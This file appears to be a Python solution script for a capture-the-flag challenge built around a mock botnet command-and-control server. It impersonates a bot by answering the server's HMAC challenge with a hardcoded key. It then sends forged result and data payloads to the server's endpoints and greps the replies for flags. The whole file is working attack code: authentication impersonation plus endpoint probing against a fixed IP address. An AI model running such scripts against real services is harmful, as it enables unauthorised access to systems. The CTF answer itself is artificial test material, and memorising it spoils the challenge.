#!/usr/bin/env python3
import hashlib, hmac, json, re, subprocess, time
C = 'http://89.108.116.126:8104'
UA = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0'
CFG = bytes.fromhex('584453851f29430a4b3310a1287c59549e37d4ceb305a50b685515d2ef62bc10')
FLAG = re.compile(r'CTF365\{[^}]{1,200}\}')
def post(p,o,tok=None):
    cmd=['curl','-sS','-m','15','-A',UA,'-X','POST',C+p,'-H','Content-Type: application/json','-d',json.dumps(o)]
    if tok: cmd+=['-H','Authorization: Bearer '+tok]
    return subprocess.run(cmd,capture_output=True,text=True,errors='replace').stdout
reg=json.loads(post('/api/register',{'bot_id':'tb01'})); ch=reg['challenge']
auth=json.loads(post('/api/auth',{'bot_id':'tb01','challenge':ch,'response':hmac.new(CFG,bytes.fromhex(ch),hashlib.sha256).hexdigest()}))
tok=auth['session_token']
shapes=[
 {'cmd':'0x42','data':{'status':'success','message':'ACK'}},
 {'bot_id':'tb01','cmd':'0x42','data':{'status':'success','message':'ACK'}},
 {'bot_id':'tb01','cmd_id':'0x42','data':{'status':'success','message':'ACK'}},
 {'cmd':'0x42','data':{'status':'success','message':'ACK'},'session_token':tok},
 {'bot_id':'tb01','status':'ready'},
 {'bot_id':'tb01','type':'screenshot','data':'x'},
 {'bot_id':'tb01','finance':{}},
]
for s in shapes:
    for p in ('/api/result','/api/data'):
        o=post(p,s,tok)
        if 'Invalid payload' not in o and 'missing' not in o:
            print(p, json.dumps(s)[:70], '->', o[:250])
            for m in FLAG.finditer(o): print('!!! ФЛАГ:', m.group(0))
    time.sleep(0.3)
print('done')
